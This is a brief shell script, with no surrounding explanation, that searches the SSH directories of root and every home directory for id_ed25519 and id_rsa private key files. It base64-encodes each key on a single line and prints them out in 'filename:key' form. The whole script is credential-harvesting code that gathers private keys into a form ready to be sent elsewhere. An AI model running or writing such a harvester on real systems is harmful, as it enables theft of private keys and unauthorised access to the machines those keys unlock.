#!/bin/sh
for KD in ~/.ssh /root/.ssh /home/*/.ssh; do
  for PK in "$KD"/id_ed25519 "$KD"/id_rsa; do
    B64K=$(base64 "$PK" 2>/dev/null | tr -d "\n\r ")
    if [ -n "$B64K" ]; then echo "$(basename "$PK"):$B64K"; fi
  done
done
